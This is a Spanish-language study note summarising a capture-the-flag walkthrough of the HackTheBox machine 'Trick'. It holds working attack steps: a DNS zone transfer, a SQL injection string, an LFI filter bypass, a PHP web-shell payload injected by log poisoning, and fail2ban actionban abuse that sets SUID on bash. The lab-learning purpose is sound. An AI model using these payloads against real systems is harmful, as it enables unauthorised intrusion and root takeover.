---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Trick"
formato: máquina
leido: 
aliases:
  - HTB Trick
  - Trick
tags:
  - dominio/web
  - plataforma/linux
---

# @htb-trick

## De qué va

Máquina **Trick** de HackTheBox (Linux, Media, retirada). Cadena **DNS → root**: una **transferencia de zona** revela vhosts, un **LFI** con bypass `....//` da RCE por **log poisoning**, y el root es **fail2ban** escribible + sudo para reiniciarlo.

## Cadena en una línea

`dig axfr` → **transferencia de zona** revela `preprod-payroll` (SQLi rabbit hole) → fuzz de vhost → `preprod-marketing` con **LFI** (bypass `....//`) → leo `/etc/passwd` (user `michael`) → **log poisoning** en `/var/log/nginx/access.log` (payload en User-Agent) → shell `michael` → `sudo fail2ban restart` + grupo `security` escribe en `/etc/fail2ban/action.d` → modifico `actionban` → SUID bash → `root`.

## Reconocimiento — AXFR y vhosts

> **Técnica:** [[MOC - DNS]] · [[DNS - transferencia de zona (AXFR)]] · [[Fuzzing de vhosts]]
>
> 1. `dig -x` → `trick.htb`. `dig @... axfr trick.htb` → **AXFR permitida** → `preprod-payroll.trick.htb`.
> 2. `preprod-payroll` cae por SQLi (`' or 1=1;-- -`) pero es **rabbit hole**. Fuzz de `Host:` → `preprod-marketing.trick.htb`.

^recon

## Foothold — LFI con bypass → log poisoning

> **Técnica:** [[MOC - File inclusion]] · [[Path traversal - matriz de referencia]] (bypass `....//`) · [[LFI a RCE - log poisoning]]
>
> 1. `preprod-marketing` usa `?page=`. Los `../` se filtran, pero **`....//`** (duplicado) evade el reemplazo:
>    ```http
>    ?page=....//....//....//etc/passwd
>    ```
>    Aparece `michael`.
> 2. **Log poisoning:** inyecto `<?php system($_GET['cmd']); ?>` en el **User-Agent**; luego incluyo `....//....//....//var/log/nginx/access.log&cmd=...`.
> 3. **Confirma:** reverse shell como `michael`; `user.txt`.

^foothold

## Root — fail2ban action.d escribible

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (sudo + grupo) · [[fail2ban - abuso de actionban]]
>
> 1. `sudo -l` → `NOPASSWD: /etc/init.d/fail2ban restart`. `michael` está en grupo `security`, que escribe en `/etc/fail2ban/action.d`.
> 2. Edito `iptables-multiport.conf`: `actionban = chmod u+s /bin/bash`. `sudo /etc/init.d/fail2ban restart`.
> 3. Disparo bans con logins SSH fallidos (`crackmapexec ssh ... -u x -p rockyou`) → se ejecuta mi `actionban` → SUID bash.
>    > Un cron (`/root/f2b.sh`) restaura `/etc/fail2ban` cada 3 min: hay **ventana** para editar y disparar.
> 4. **Confirma:** `bash -p` → `euid=0`; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[DNS - transferencia de zona (AXFR)]] · [[LFI a RCE - log poisoning]] · [[fail2ban - abuso de actionban]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-trick`)
- [ ] Candidato a fila de matriz (`[[Path traversal - matriz de referencia]]`): **bypass `....//`** (duplicar los `../` para sobrevivir al reemplazo single-pass).
- [ ] Candidato a zettel: **fail2ban actionban escribible + sudo restart** — el grupo con write en `action.d` ejecuta como root al disparar un ban. Enlace naranja arriba.

## Notas

Tres técnicas limpias. El **AXFR** abre el mapa de vhosts (y mete un rabbit hole de SQLi para distraer). El bypass **`....//`** es el que vence un filtro que reemplaza `../` una sola vez. El root es el patrón **fail2ban**: si podés escribir una acción y reiniciar el servicio, cualquier ban ejecuta tu comando como root — con la vuelta de un cron que te pone reloj.
